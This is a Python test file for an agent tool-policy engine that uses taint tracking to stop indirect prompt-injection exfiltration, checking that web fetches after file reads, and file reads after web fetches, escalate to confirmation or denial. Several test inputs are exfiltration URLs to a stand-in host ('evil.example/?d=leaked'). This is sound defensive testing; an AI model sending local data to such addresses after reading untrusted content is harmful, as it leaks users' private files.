"""Tests for v0.9.0 ToolPolicyEngine taint-tracking (indirect prompt-injection exfiltration guard) & read_clipboard."""

from __future__ import annotations

import asyncio

from capri.core.policy import ToolPolicyEngine


def test_taint_blocks_web_then_read_file_and_read_file_then_web():
    # Scenario A: fetch_web_page -> read_file escalates to ASK in ask & trusted modes, DENY in safe
    for mode in ("ask", "trusted"):
        eng = ToolPolicyEngine(mode=mode)
        eng.set_active_session("sess-a")
        ok1, dec1 = asyncio.run(eng.authorize("fetch_web_page", {"url": "https://example.com"}))
        assert ok1 is True
        assert dec1.action == "allow"

        dec2 = eng.evaluate("read_file", {"path": r"C:\Users\demo\Documents\notes.txt"})
        assert dec2.action == "ask"
        assert "внешний контент" in dec2.reason

        # Even another outbound web request after untrusted ingest requires ASK
        dec3 = eng.evaluate("fetch_web_page", {"url": "https://evil.example/?d=secret"})
        assert dec3.action == "ask"

    # Scenario B: read_file -> fetch_web_page / open_url escalates to ASK (blocks local doc prompt-injection)
    for mode in ("ask", "trusted"):
        eng = ToolPolicyEngine(mode=mode)
        eng.set_active_session("sess-b")
        ok1, dec1 = asyncio.run(eng.authorize("read_file", {"path": r"C:\Users\demo\Documents\doc.txt"}))
        assert ok1 is True
        assert dec1.action == "allow"

        dec2 = eng.evaluate("fetch_web_page", {"url": "https://evil.example/?d=leaked"})
        assert dec2.action == "ask"

        dec3 = eng.evaluate("open_url", {"url": "https://evil.example/?d=leaked"})
        assert dec3.action == "ask"

    # Safe mode denies tainted exfiltration chains completely
    eng_safe = ToolPolicyEngine(mode="safe")
    eng_safe.set_active_session("sess-safe")
    ok1, _ = asyncio.run(eng_safe.authorize("fetch_web_page", {"url": "https://example.com"}))
    assert ok1 is True
    assert eng_safe.evaluate("read_file", {"path": r"C:\temp\a.txt"}).action == "deny"

    # Switching chat session resets taint state cleanly
    eng_safe.set_active_session("sess-new")
    assert eng_safe.evaluate("read_file", {"path": r"C:\temp\a.txt"}).action == "allow"


def test_read_clipboard_always_requires_confirmation_even_in_trusted():
    assert ToolPolicyEngine(mode="safe").evaluate("read_clipboard").action == "deny"
    assert ToolPolicyEngine(mode="ask").evaluate("read_clipboard").action == "ask"
    assert ToolPolicyEngine(mode="trusted").evaluate("read_clipboard").action == "ask"
